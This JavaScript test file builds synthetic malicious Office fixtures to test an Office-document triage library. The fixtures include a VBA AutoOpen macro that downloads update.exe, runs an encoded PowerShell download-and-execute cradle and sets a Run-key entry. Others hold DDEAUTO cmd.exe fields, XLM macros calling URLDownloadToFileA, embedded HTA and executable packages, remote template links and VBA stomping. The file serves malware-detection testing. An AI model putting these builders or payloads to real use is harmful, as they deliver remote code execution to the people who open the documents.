// Office document analysis tests (src/lib/docs: cfb, ovba, vbaTriage, xlm, oleObjects,
// ooxml, rtf, onenote, msi, officeTriage). All fixtures are generated here: a Compound
// File writer, an MS-OVBA compressor, VBA project / BIFF8 / OOXML / RTF / OneNote / MSI
// builders. Expected values for the generated fixtures were cross-checked once against
// independent reference tooling (see the officeDocs agent report).
//
// Run:  node tests/officeDocs.test.mjs
//       node tests/officeDocs.test.mjs --write-fixtures DIR   (also writes the fixtures)
import fs from 'fs';
import path from 'path';
import { createHash } from 'crypto';
import { zipSync } from 'fflate';

import { parseCFB, readStream, readOleProperties, findEntry } from '../src/lib/docs/cfb.js';
import { decompressOvba, extractVba, decryptProjectValue } from '../src/lib/docs/ovba.js';
import { triageVba, decodeStrings } from '../src/lib/docs/vbaTriage.js';
import { parseBiffWorkbook } from '../src/lib/docs/xlm.js';
import { analyzeRtf } from '../src/lib/docs/rtf.js';
import { analyzeOneNote, detectOneNote } from '../src/lib/docs/onenote.js';
import { parseMsi, decodeMsiStreamName, decodeCustomActionType } from '../src/lib/docs/msi.js';
import { extractWordFields, classifyExternalRel } from '../src/lib/docs/ooxml.js';
import { analyzeOfficeFile, OPS, PARAMS } from '../src/lib/docs/officeTriage.js';

let pass = 0, fail = 0;
function ok(name, cond, detail = '') {
  if (cond) { pass++; console.log(`PASS  ${name}`); }
  else { fail++; console.log(`FAIL  ${name}${detail ? '  ' + String(detail).slice(0, 400) : ''}`); }
}
function eq(name, got, want) {
  const g = JSON.stringify(got), w = JSON.stringify(want);
  ok(name, g === w, g === w ? '' : `\n   want=${w}\n   got =${g}`);
}
const md5 = (b) => createHash('md5').update(b).digest('hex');
const hex = (b) => Buffer.from(b).toString('hex');
const enc = (s) => new Uint8Array(Buffer.from(s, 'latin1'));
const utf16 = (s) => new Uint8Array(Buffer.from(s, 'utf16le'));
function cat(...parts) {
  const n = parts.reduce((a, p) => a + p.length, 0);
  const out = new Uint8Array(n); let o = 0;
  for (const p of parts) { out.set(p, o); o += p.length; }
  return out;
}
const le16 = (v) => Uint8Array.of(v & 255, (v >> 8) & 255);
const le32 = (v) => Uint8Array.of(v & 255, (v >>> 8) & 255, (v >>> 16) & 255, (v >>> 24) & 255);

// ===========================================================================
// Compound File writer (v3, 512-byte sectors, mini stream for streams < 4096)
// ===========================================================================
function guidBytes(g) {
  const h = g.replace(/[{}-]/g, '');
  const b = Buffer.from(h, 'hex');
  return Uint8Array.from([b[3], b[2], b[1], b[0], b[5], b[4], b[7], b[6], ...b.subarray(8)]);
}
function cfbCompare(a, b) {
  if (a.length !== b.length) return a.length - b.length;
  const A = a.toUpperCase(), B = b.toUpperCase();
  return A < B ? -1 : A > B ? 1 : 0;
}
export function cfbBuild(files, clsids = {}) {
  const root = { name: 'Root Entry', type: 5, children: [], clsid: clsids[''] };
  const storages = { '': root };
  for (const f of files) {
    const parts = f.path.split('/');
    let parent = root, acc = '';
    for (let i = 0; i < parts.length - 1; i++) {
      acc = acc ? acc + '/' + parts[i] : parts[i];
      if (!storages[acc]) { storages[acc] = { name: parts[i], type: 1, children: [], clsid: clsids[acc] }; parent.children.push(storages[acc]); }
      parent = storages[acc];
    }
    parent.children.push({ name: parts[parts.length - 1], type: 2, data: f.data });
  }
  const entries = [];
  const addAll = (node) => { node.id = entries.length; entries.push(node); for (const c of node.children || []) addAll(c); };
  addAll(root);
  for (const e of entries) { e.left = -1; e.right = -1; e.child = -1; }
  const tree = (list) => {
    if (!list.length) return -1;
    const m = list.length >> 1;
    const n = list[m];
    n.left = tree(list.slice(0, m)); n.right = tree(list.slice(m + 1));
    return n.id;
  };
  for (const e of entries) if (e.children) e.child = tree(e.children.slice().sort((a, b) => cfbCompare(a.name, b.name)));
  // mini stream
  const mini = [], miniFat = [];
  const regular = [];
  for (const e of entries) {
    if (e.type !== 2) continue;
    if (e.data.length < 4096) {
      const n = Math.ceil(e.data.length / 64);
      e.start = n ? mini.length : -2;
      for (let i = 0; i < n; i++) { mini.push(e.data.subarray(i * 64, i * 64 + 64)); miniFat.push(i === n - 1 ? -2 : mini.length); }
    } else regular.push(e);
  }
  const miniBytes = new Uint8Array(mini.length * 64);
  mini.forEach((c, i) => miniBytes.set(c, i * 64));
  const secs = (n) => Math.ceil(n / 512);
  const dirSecs = secs(entries.length * 128);
  const mfSecs = secs(miniFat.length * 4);
  const msSecs = secs(miniBytes.length);
  const regSecs = regular.map((e) => secs(e.data.length));
  const content = dirSecs + mfSecs + msSecs + regSecs.reduce((a, b) => a + b, 0);
  let nFat = 1;
  while (nFat * 128 < content + nFat) nFat++;
  if (nFat > 109) throw new Error('fixture too big for header DIFAT');
  const fat = [];
  for (let i = 0; i < nFat; i++) fat.push(-3);
  const chainOf = (n) => { const s = fat.length; for (let i = 0; i < n; i++) fat.push(i === n - 1 ? -2 : fat.length + 1); return n ? s : -2; };
  const dirStart = chainOf(dirSecs);
  const mfStart = chainOf(mfSecs);
  const msStart = chainOf(msSecs);
  regular.forEach((e, i) => { e.start = chainOf(regSecs[i]); });
  const total = fat.length;
  const out = new Uint8Array(512 + total * 512);
  const dv = new DataView(out.buffer);
  out.set([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1], 0);
  dv.setUint16(0x18, 0x3E, true); dv.setUint16(0x1A, 3, true); dv.setUint16(0x1C, 0xFFFE, true);
  dv.setUint16(0x1E, 9, true); dv.setUint16(0x20, 6, true);
  dv.setUint32(0x2C, nFat, true); dv.setUint32(0x30, dirStart, true); dv.setUint32(0x38, 4096, true);
  dv.setInt32(0x3C, mfSecs ? mfStart : -2, true); dv.setUint32(0x40, mfSecs, true);
  dv.setInt32(0x44, -2, true); dv.setUint32(0x48, 0, true);
  for (let i = 0; i < 109; i++) dv.setInt32(0x4C + i * 4, i < nFat ? i : -1, true);
  const so = (s) => 512 + s * 512;
  fat.forEach((v, i) => dv.setInt32(so(0) + i * 4, v, true));
  for (let i = fat.length; i < nFat * 128; i++) dv.setInt32(so(0) + i * 4, -1, true);
  const mfOff = so(mfStart);
  miniFat.forEach((v, i) => dv.setInt32(mfOff + i * 4, v, true));
  for (let i = miniFat.length; i < mfSecs * 128; i++) dv.setInt32(mfOff + i * 4, -1, true);
  if (msSecs) out.set(miniBytes, so(msStart));
  for (const e of regular) out.set(e.data, so(e.start));
  entries.forEach((e, i) => {
    const o = so(dirStart) + i * 128;
    const nm = utf16(e.name);
    out.set(nm, o); dv.setUint16(o + 64, nm.length + 2, true);
    out[o + 66] = e.type; out[o + 67] = 1;
    dv.setInt32(o + 68, e.left, true); dv.setInt32(o + 72, e.right, true); dv.setInt32(o + 76, e.child, true);
    if (e.clsid) out.set(guidBytes(e.clsid), o + 80);
    if (e.type === 5) { dv.setInt32(o + 116, msSecs ? msStart : -2, true); dv.setUint32(o + 120, miniBytes.length, true); }
    else if (e.type === 2) { dv.setInt32(o + 116, e.start, true); dv.setUint32(o + 120, e.data.length, true); }
    else dv.setInt32(o + 116, 0, true);
  });
  for (let i = entries.length; i < dirSecs * 4; i++) {
    const o = so(dirStart) + i * 128;
    dv.setInt32(o + 68, -1, true); dv.setInt32(o + 72, -1, true); dv.setInt32(o + 76, -1, true);
  }
  return out;
}

// ===========================================================================
// MS-OVBA compression (2.4.1.3) - greedy LZ77 inside 4096-byte chunks
// ===========================================================================
export function ovbaCompress(src) {
  const out = [1];
  for (let cs = 0; cs < src.length || (cs === 0 && src.length === 0); cs += 4096) {
    const ce = Math.min(src.length, cs + 4096);
    const body = [];
    let d = cs;
    while (d < ce) {
      const fi = body.length; body.push(0); let flag = 0;
      for (let bit = 0; bit < 8 && d < ce; bit++) {
        const diff = d - cs;
        let bitCount = 4; while ((1 << bitCount) < diff) bitCount++;
        const lengthMask = 0xFFFF >> bitCount;
        const maxLen = lengthMask + 3;
        let bestLen = 0, bestOff = 0;
        for (let c = d - 1; c >= cs; c--) {
          let l = 0;
          while (d + l < ce && l < maxLen && src[c + l] === src[d + l]) l++;
          if (l > bestLen) { bestLen = l; bestOff = d - c; }
        }
        if (bestLen >= 3) {
          const token = ((bestOff - 1) << (16 - bitCount)) | (bestLen - 3);
          body.push(token & 255, token >> 8); flag |= 1 << bit; d += bestLen;
        } else body.push(src[d++]);
      }
      body[fi] = flag;
    }
    const header = ((body.length + 2 - 3) & 0x0FFF) | 0x3000 | 0x8000;
    out.push(header & 255, header >> 8, ...body);
    if (src.length === 0) break;
  }
  return Uint8Array.from(out);
}

// ===========================================================================
// VBA project builder (dir, PROJECT, _VBA_PROJECT, module streams)
// ===========================================================================
function rec(id, data) { return cat(le16(id), le32(data.length), data); }
function encryptProjectValue(data, seed = 0x5A, projKey = 0x33) {
  const outb = [seed, seed ^ 2, seed ^ projKey];
  let unenc1 = projKey, enc1 = seed ^ projKey, enc2 = seed ^ 2;
  const push = (v) => { const be = (v ^ ((enc2 + unenc1) & 255)) & 255; outb.push(be); enc2 = enc1; enc1 = be; unenc1 = v; };
  const ignored = (seed & 6) >> 1;
  for (let i = 0; i < ignored; i++) push(7);
  for (const v of le32(data.length)) push(v);
  for (const v of data) push(v);
  return Buffer.from(outb).toString('hex').toUpperCase();
}
export function buildVbaProject(modules, { protect = false, prefix = '' } = {}) {
  const files = [];
  const dirParts = [
    rec(0x01, le32(1)), rec(0x02, le32(0x409)), rec(0x14, le32(0x409)), rec(0x03, le16(1252)),
    rec(0x04, enc('VBAProject')), rec(0x05, new Uint8Array(0)), rec(0x40, new Uint8Array(0)),
    rec(0x06, new Uint8Array(0)), rec(0x3D, new Uint8Array(0)), rec(0x07, le32(0)), rec(0x08, le32(0)),
    cat(le16(0x09), le32(4), le32(1234), le16(5)),
    rec(0x0C, new Uint8Array(0)), rec(0x3C, new Uint8Array(0)),
    rec(0x16, enc('stdole')), rec(0x3E, utf16('stdole')),
    (() => { const lib = enc('*\\G{00020430-0000-0000-C000-000000000046}#2.0#0#C:\\Windows\\System32\\stdole2.tlb#OLE Automation'); return rec(0x0D, cat(le32(lib.length), lib, le32(0), le16(0))); })(),
    rec(0x0F, le16(modules.length)), rec(0x13, le16(0xFFFF)),
  ];
  for (const m of modules) {
    const src = enc(m.source.replace(/\r?\n/g, '\r\n'));
    const pcode = m.pcode || new Uint8Array(32);
    const stream = cat(pcode, m.dropSource ? new Uint8Array(0) : ovbaCompress(src));
    files.push({ path: prefix + 'VBA/' + m.name, data: stream });
    dirParts.push(rec(0x19, enc(m.name)), rec(0x47, utf16(m.name)), rec(0x1A, enc(m.name)), rec(0x32, utf16(m.name)),
      rec(0x1C, new Uint8Array(0)), rec(0x48, new Uint8Array(0)), rec(0x31, le32(pcode.length)), rec(0x1E, le32(0)),
      rec(0x2C, le16(0xFFFF)), rec(m.type === 'document' || m.type === 'form' ? 0x22 : 0x21, new Uint8Array(0)), rec(0x2B, new Uint8Array(0)));
  }
  dirParts.push(rec(0x10, new Uint8Array(0)));
  files.push({ path: prefix + 'VBA/dir', data: ovbaCompress(cat(...dirParts)) });
  files.push({ path: prefix + 'VBA/_VBA_PROJECT', data: Uint8Array.of(0xCC, 0x61, 0xFF, 0xFF, 0x00, 0x00, 0x00) });
  const lines = ['ID="{1B2C3D4E-0000-4000-8000-0123456789AB}"'];
  for (const m of modules) lines.push(m.type === 'document' ? `Document=${m.name}/&H00000000` : m.type === 'form' ? `BaseClass=${m.name}` : `Module=${m.name}`);
  lines.push('Name="VBAProject"', 'HelpContextID="0"', 'VersionCompatible32="393222000"');
  const dpb = protect ? Uint8Array.from([0xFF, 1, 2, 3, ...new Array(25).fill(0x41)]) : Uint8Array.of(0);
  lines.push(`CMG="${encryptProjectValue(le32(protect ? 7 : 0))}"`, `DPB="${encryptProjectValue(dpb, 0x31)}"`, `GC="${encryptProjectValue(Uint8Array.of(protect ? 0 : 0xFF), 0x77)}"`);
  lines.push('', '[Host Extender Info]', '&H00000001={3832D640-CF90-11CF-8E43-00A0C911005A};VBE;&H00000000', '', '[Workspace]');
  for (const m of modules) lines.push(`${m.name}=0, 0, 0, 0, C`);
  files.push({ path: prefix + 'PROJECT', data: enc(lines.join('\r\n') + '\r\n') });
  files.push({ path: prefix + 'PROJECTwm', data: cat(...modules.flatMap((m) => [enc(m.name + '\0'), utf16(m.name + '\0')]), Uint8Array.of(0, 0)) });
  return files;
}

const PS_B64 = Buffer.from('IEX (New-Object Net.WebClient).DownloadString("http://example.com/p.ps1")', 'utf16le').toString('base64');
const MODULE1_SRC = [
  'Attribute VB_Name = "Module1"',
  'Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal pCaller As LongPtr, ByVal szURL As String, ByVal szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As LongPtr) As Long',
  'Sub AutoOpen()',
  '    Dim u As String, p As String, s As String',
  '    u = "http://192.0.2.10/files/update.exe"',
  '    p = Environ("TEMP") & "\\update.exe"',
  '    URLDownloadToFileA 0, u, p, 0, 0',
  '    s = Chr(99) & Chr(109) & Chr(100) & ".exe /c " & StrReverse("exe.daolnwod")',
  '    Set sh = CreateObject("WScript.Shell")',
  `    sh.Run "powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand " & "${PS_B64}", 0`,
  '    x = "68747470733a2f2f6578616d706c652e636f6d2f612e6a73"',
  '    Set w = GetObject("winmgmts:\\\\.\\root\\cimv2:Win32_Process")',
  '    w.Create "calc.exe", Null, Null, pid',
  '    CreateObject("Scripting.FileSystemObject").CreateTextFile("C:\\Users\\Public\\a.vbs")',
  '    sh.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd", p',
  'End Sub',
].join('\n') + '\n';
const THISDOC_SRC = [
  'Attribute VB_Name = "ThisDocument"',
  'Attribute VB_Base = "1Normal.ThisDocument"',
  'Attribute VB_GlobalNameSpace = False',
  'Attribute VB_Creatable = False',
  'Attribute VB_PredeclaredId = True',
  'Attribute VB_Exposed = True',
  'Attribute VB_TemplateDerived = True',
  'Attribute VB_Customizable = True',
  'Private Sub Document_Open()',
  '    AutoOpen',
  'End Sub',
].join('\n') + '\n';
const pcodeWith = (...strs) => cat(Uint8Array.of(1, 0, 0xB6, 0, 0xFF, 0xFF), ...strs.map((s) => cat(enc(s), Uint8Array.of(0, 0x10, 0))), new Uint8Array(16));

function buildSuspiciousVba(prefix = '') {
  return buildVbaProject([
    { name: 'ThisDocument', type: 'document', source: THISDOC_SRC },
    { name: 'Module1', type: 'standard', source: MODULE1_SRC, pcode: pcodeWith('http://192.0.2.10/files/update.exe', 'WScript.Shell') },
  ], { prefix });
}
function buildStompedVba() {
  return buildVbaProject([
    { name: 'ThisDocument', type: 'document', source: THISDOC_SRC },
    { name: 'Module1', type: 'standard', source: 'Attribute VB_Name = "Module1"\n', pcode: pcodeWith('http://198.51.100.7/stage2.bin', 'Scripting.FileSystemObject') },
    { name: 'Module2', type: 'standard', source: '', dropSource: true, pcode: pcodeWith('Shell.Application') },
  ]);
}

// ===========================================================================
// Property set (SummaryInformation) writer
// ===========================================================================
function buildSummaryInfo(props) {
  // props: [[id, vt, value]]
  const vals = props.map(([id, vt, v]) => {
    let body;
    if (vt === 0x02) body = cat(le16(v), le16(0));
    else if (vt === 0x03) body = le32(v);
    else if (vt === 0x1E) { const s = enc(v + '\0'); const pad = (4 - (s.length % 4)) % 4; body = cat(le32(s.length), s, new Uint8Array(pad)); }
    else if (vt === 0x40) { const t = BigInt(Date.parse(v)) * 10000n + 116444736000000000n; body = cat(le32(Number(t & 0xFFFFFFFFn)), le32(Number(t >> 32n))); }
    return cat(le32(vt), body);
  });
  const tableLen = 8 + props.length * 8;
  let off = tableLen;
  const pairs = props.map(([id], i) => { const p = cat(le32(id), le32(off)); off += vals[i].length; return p; });
  const section = cat(le32(off), le32(props.length), ...pairs, ...vals);
  const header = cat(le16(0xFFFE), le16(0), le32(0x00020006), new Uint8Array(16), le32(1), guidBytes('F29F85E0-4FF9-1068-AB91-08002B27B3D9'), le32(48));
  return cat(header, section);
}

// ===========================================================================
// BIFF8 workbook with an Excel 4.0 macro sheet
// ===========================================================================
function biff(type, data) { return cat(le16(type), le16(data.length), data); }
function xlStr(s) { return cat(Uint8Array.of(s.length, 0), enc(s)); }        // ShortXLUnicodeString
function tStr(s) { return cat(Uint8Array.of(0x17, s.length, 0), enc(s)); }
const tFuncVar = (n, id) => Uint8Array.of(0x42, n, id & 255, id >> 8);
const tFunc = (id) => Uint8Array.of(0x41, id & 255, id >> 8);
const tInt = (v) => Uint8Array.of(0x1E, v & 255, v >> 8);
function formulaRec(row, col, rgce) {
  return biff(0x0006, cat(le16(row), le16(col), le16(15), new Uint8Array(8), le16(0), le32(0), le16(rgce.length), rgce));
}
export function buildXlmWorkbook() {
  const bof = (dt) => biff(0x0809, cat(le16(0x0600), le16(dt), le16(0x0DBB), le16(0x07CC), le32(0), le32(0x0006)));
  const eof = biff(0x000A, new Uint8Array(0));
  const sheetRec = (pos, hs, dt, name) => biff(0x0085, cat(le32(pos), Uint8Array.of(hs, dt), xlStr(name)));
  const supbook = biff(0x01AE, cat(le16(2), le16(0x0401)));
  const externsheet = biff(0x0017, cat(le16(1), le16(0), le16(0), le16(0)));
  const nameRgce = Uint8Array.of(0x3A, 0, 0, 0, 0, 0, 0);
  const name = biff(0x0018, cat(le16(0x0020), Uint8Array.of(0, 1), le16(nameRgce.length), le16(0), le16(0), new Uint8Array(4), Uint8Array.of(0, 1), nameRgce));
  const macro = cat(
    bof(0x0040),
    formulaRec(0, 0, cat(tStr('calc.exe'), tFuncVar(1, 0x006E))),
    formulaRec(1, 0, cat(tStr('Kernel32'), tStr('CreateDirectoryA'), tStr('JCJ'), tStr('C:\\Temp\\x'), tInt(0), tFuncVar(5, 0x0096))),
    formulaRec(2, 0, cat(tStr('urlmon'), tStr('URLDownloadToFileA'), tStr('JJCCJJ'), tStr('DL'), tFuncVar(4, 0x0095))),
    formulaRec(3, 0, cat(tInt(104), tFunc(0x006F), tInt(116), tFunc(0x006F), Uint8Array.of(0x08))),
    formulaRec(4, 0, tFuncVar(0, 0x0036)),
    eof);
  const sheet = cat(bof(0x0010), eof);
  const build = (p1, p2) => cat(bof(0x0005), sheetRec(p1, 2, 1, 'Macro1'), sheetRec(p2, 0, 0, 'Sheet1'), supbook, externsheet, name, eof);
  const globalsLen = build(0, 0).length;
  const globals = build(globalsLen, globalsLen + macro.length);
  return cat(globals, macro, sheet);
}

// ===========================================================================
// OLE objects: Ole10Native, OLE1, \x01Ole with URL moniker
// ===========================================================================
function nativePackage(fileName, src, temp, payload, withSize = true) {
  const body = cat(le16(2), enc(fileName + '\0'), enc(src + '\0'), le32(0x00030000), le32(temp.length + 1), enc(temp + '\0'), le32(payload.length), payload);
  return withSize ? cat(le32(body.length), body) : body;
}
function ole1(className, data) {
  const lp = (s) => { const b = enc(s ? s + '\0' : ''); return cat(le32(b.length), b); };
  return cat(le32(0x00000501), le32(2), lp(className), lp(''), lp(''), le32(data.length), data);
}
function oleStreamWithUrlMoniker(url) {
  const u = utf16(url + '\0');
  const moniker = cat(guidBytes('79EAC9E0-BAF9-11CE-8C82-00AA004BA90B'), le32(u.length), u);
  return cat(le32(0x02000001), le32(1), le32(0), le32(0), le32(0), le32(moniker.length), moniker);
}
const FAKE_EXE = cat(enc('MZ'), new Uint8Array(58), le32(64), enc('PE\0\0'), new Uint8Array(100).fill(0x90));

// ===========================================================================
// Fixtures
// ===========================================================================
function buildDoc() {
  const word = cat(Uint8Array.of(0xEC, 0xA5, 0xC1, 0), new Uint8Array(0x200), enc('\x13 DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe" \x14result\x15 more text'));
  return cfbBuild([
    { path: 'WordDocument', data: word },
    { path: '1Table', data: new Uint8Array(64) },
    { path: '\x05SummaryInformation', data: buildSummaryInfo([[1, 0x02, 1252], [2, 0x1E, 'Quarterly report'], [4, 0x1E, 'Alice'], [7, 0x1E, 'Normal.dotm'], [8, 0x1E, 'Mallory'], [9, 0x1E, '7'], [12, 0x40, '2024-01-02T03:04:05Z'], [13, 0x40, '2024-02-03T04:05:06Z'], [14, 0x03, 3], [18, 0x1E, 'Microsoft Office Word']]) },
    ...buildSuspiciousVba('Macros/'),
    { path: 'ObjectPool/_1600000000/\x01Ole10Native', data: nativePackage('invoice.exe', 'C:\\Users\\bob\\invoice.exe', 'C:\\Users\\bob\\AppData\\Local\\Temp\\invoice.exe', FAKE_EXE) },
    { path: 'ObjectPool/_1600000000/\x01CompObj', data: cat(le32(0xFFFE0001), le32(0x00000A03), new Uint8Array(20), le32(12), enc('OLE Package\0'), le32(0), le32(8), enc('Package\0'), le32(0x71B239F4), le32(0), le32(0), le32(0)) },
  ], { '': '00020906-0000-0000-C000-000000000046', 'ObjectPool/_1600000000': '0003000C-0000-0000-C000-000000000046' });
}
function buildDocm() {
  const vbaBin = cfbBuild(buildSuspiciousVba());
  const R = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
  const files = {
    '[Content_Types].xml': `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/><Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/><Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/><Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/><Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/></Types>`,
    '_rels/.rels': `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${R}/officeDocument" Target="word/document.xml"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/><Relationship Id="rId3" Type="${R}/extended-properties" Target="docProps/app.xml"/><Relationship Id="rId4" Type="http://schemas.microsoft.com/office/2006/relationships/ui/extensibility" Target="customUI/customUI.xml"/></Relationships>`,
    'word/_rels/document.xml.rels': `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/><Relationship Id="rId2" Type="${R}/settings" Target="settings.xml"/><Relationship Id="rId3" Type="${R}/hyperlink" Target="https://example.com/info" TargetMode="External"/><Relationship Id="rId4" Type="${R}/oleObject" Target="http://192.0.2.5/obj.doc" TargetMode="External"/><Relationship Id="rId5" Type="${R}/image" Target="\\\\198.51.100.9\\share\\p.png" TargetMode="External"/><Relationship Id="rId6" Type="${R}/control" Target="activeX/activeX1.xml"/></Relationships>`,
    'word/_rels/settings.xml.rels': `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="${R}/attachedTemplate" Target="https://example.com/templates/report.dotm" TargetMode="External"/></Relationships>`,
    'word/document.xml': `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:fldSimple w:instr=" DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe &quot;/k calc.exe&quot; "><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p><w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> INCLUDEPICTURE "http://exa</w:instrText></w:r><w:r><w:instrText>mple.com/a.png" \\d </w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>img</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p></w:body></w:document>`,
    'word/settings.xml': `<?xml version="1.0" encoding="UTF-8"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="${R}"><w:attachedTemplate r:id="rId1"/></w:settings>`,
    'word/activeX/activeX1.xml': `<?xml version="1.0" encoding="UTF-8"?><ax:ocx ax:classid="{8BD21D40-EC42-11CE-9E0D-00AA006002F3}" ax:persistence="persistPropertyBag" xmlns:ax="http://schemas.microsoft.com/office/2006/activeX"/>`,
    'customUI/customUI.xml': `<customUI xmlns="http://schemas.microsoft.com/office/2006/01/customui" onLoad="Module1.RibbonLoad"><ribbon/></customUI>`,
    'docProps/core.xml': `<?xml version="1.0" encoding="UTF-8"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/"><dc:title>Invoice 2024</dc:title><dc:creator>Alice</dc:creator><cp:lastModifiedBy>Mallory</cp:lastModifiedBy><dcterms:created>2024-01-02T03:04:05Z</dcterms:created><dcterms:modified>2024-02-03T04:05:06Z</dcterms:modified></cp:coreProperties>`,
    'docProps/app.xml': `<?xml version="1.0" encoding="UTF-8"?><Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties"><Template>Normal.dotm</Template><Application>Microsoft Office Word</Application><Company>Example Corp</Company><Pages>1</Pages></Properties>`,
  };
  const z = {};
  for (const [k, v] of Object.entries(files)) z[k] = new TextEncoder().encode(v);
  z['word/vbaProject.bin'] = vbaBin;
  return zipSync(z, { level: 6 });
}
function buildXls() {
  return cfbBuild([
    { path: 'Workbook', data: buildXlmWorkbook() },
    { path: '\x05SummaryInformation', data: buildSummaryInfo([[1, 0x02, 1252], [4, 0x1E, 'Bob'], [18, 0x1E, 'Microsoft Excel']]) },
  ], { '': '00020820-0000-0000-C000-000000000046' });
}
function hexJunk(b) {
  // hex with whitespace, CR/LF and junk characters that Word ignores
  let s = '';
  for (let i = 0; i < b.length; i++) { s += b[i].toString(16).padStart(2, '0'); if (i % 16 === 15) s += '\r\n'; else if (i % 7 === 3) s += ' '; else if (i % 11 === 5) s += 'zz'; }
  return s;
}
function buildRtf() {
  const pkg = ole1('Package', nativePackage('report.hta', 'C:\\x\\report.hta', 'C:\\Temp\\report.hta', enc('<html><script>new ActiveXObject("WScript.Shell").Run("calc")</script></html>'), false));
  const eqCfb = cfbBuild([{ path: 'Equation Native', data: cat(le16(28), le32(0x00020003), le16(0xC1C3), le32(40), new Uint8Array(40).fill(0x41)) }], { '': '0002CE02-0000-0000-C000-000000000046' });
  const eqObj = ole1('Equation.3', eqCfb);
  const linkCfb = cfbBuild([{ path: '\x01Ole', data: oleStreamWithUrlMoniker('http://203.0.113.4/payload.hta') }], { '': '00000300-0000-0000-C000-000000000046' });
  const linkObj = ole1('OLE2Link', linkCfb);
  const eqHex = hex(eqObj);
  const half = eqHex.length >> 1;
  const binPart = eqObj.subarray(half >> 1);
  const eqFirst = eqHex.slice(0, (half >> 1) * 2);
  return enc('{\\rtf1\\ansi{\\*\\template http://example.com/t.dotm}{\\*\\listoverridetable{\\listoverride\\listid1\\listoverridecount5\\ls1}}\n'
    + '{\\field{\\*\\fldinst DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"}{\\fldrslt x}}\n'
    + '{\\object\\objemb{\\*\\objclass Package}{\\*\\objdata ' + hexJunk(pkg) + '}}\n'
    + '{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata ' + eqFirst + '\\bin' + binPart.length + ' ' + Buffer.from(binPart).toString('latin1') + '}}\n'
    + '{\\object\\objautlink\\objupdate{\\*\\objclass OLE2Link}{\\*\\objdata ' + hex(linkObj) + '}}\n'
    + '}');
}
const ONE_HEAD = [0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, 0xAE, 0xB1, 0x53, 0x78, 0xD0, 0x29, 0x96, 0xD3];
const FDSO_H = [0xE7, 0x16, 0xE3, 0xBD, 0x65, 0x26, 0x11, 0x45, 0xA4, 0xC4, 0x8D, 0x4D, 0x0B, 0x7A, 0x9E, 0xAC];
const FDSO_F = [0x22, 0xA7, 0xFB, 0x71, 0x79, 0x0F, 0x0B, 0x4A, 0xBB, 0x13, 0x89, 0x92, 0x56, 0x42, 0x6B, 0x24];
function fdso(data) {
  const pad = (8 - (data.length % 8)) % 8;
  return cat(Uint8Array.from(FDSO_H), le32(data.length), le32(0), le32(0), le32(0), le32(0), data, new Uint8Array(pad), Uint8Array.from(FDSO_F));
}
function buildOne() {
  const head = cat(Uint8Array.from(ONE_HEAD), new Uint8Array(1024 - 16));
  return cat(head, utf16('invoice.hta\0'), new Uint8Array(6), utf16('Double-click to view https://example.com/doc\0'), new Uint8Array(10), fdso(FAKE_EXE), new Uint8Array(4), fdso(enc('<script>alert(1)</script>')), new Uint8Array(32));
}

// ---- MSI writer ----
function mimeVal(c) {
  const x = c.charCodeAt(0);
  if (x >= 48 && x <= 57) return x - 48;
  if (x >= 65 && x <= 90) return x - 55;
  if (x >= 97 && x <= 122) return x - 61;
  if (c === '.') return 62; if (c === '_') return 63; return null;
}
export function encodeMsiName(name, isTable) {
  let out = isTable ? String.fromCharCode(0x4840) : '';
  for (let i = 0; i < name.length; i++) {
    const v1 = mimeVal(name[i]);
    if (v1 == null) { out += name[i]; continue; }
    const v2 = i + 1 < name.length ? mimeVal(name[i + 1]) : null;
    if (v2 != null) { out += String.fromCharCode(0x3800 + (v2 << 6) + v1); i++; }
    else out += String.fromCharCode(0x4800 + v1);
  }
  return out;
}
